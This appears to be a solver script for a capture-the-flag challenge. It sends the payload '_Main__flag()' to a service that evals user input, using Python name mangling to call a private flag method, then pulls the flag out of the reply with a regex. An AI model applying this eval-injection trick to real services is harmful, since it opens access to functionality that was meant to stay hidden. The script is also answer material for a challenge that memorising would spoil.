import re
import sys

# The service evals f"Main.{code}" when code fullmatches \w+\(\).
# Private method Main.__flag is name-mangled at class-definition time to
# Main._Main__flag, so the payload must use the mangled name.
PAYLOAD = "_Main__flag()\n"

sys.stdout.write(PAYLOAD)
sys.stdout.flush()

flag = None
for _ in range(20):
    line = sys.stdin.readline()
    if not line:
        break
    text = line.replace(">>> Main.", "").strip()
    if text:
        print(text, file=sys.stderr)
    m = re.search(r"[A-Za-z0-9_]+\{[^}\s]*\}", text)
    if m:
        flag = m.group(0)
        break

if flag:
    print(flag, file=sys.stderr)
else:
    print("flag not found in response", file=sys.stderr)
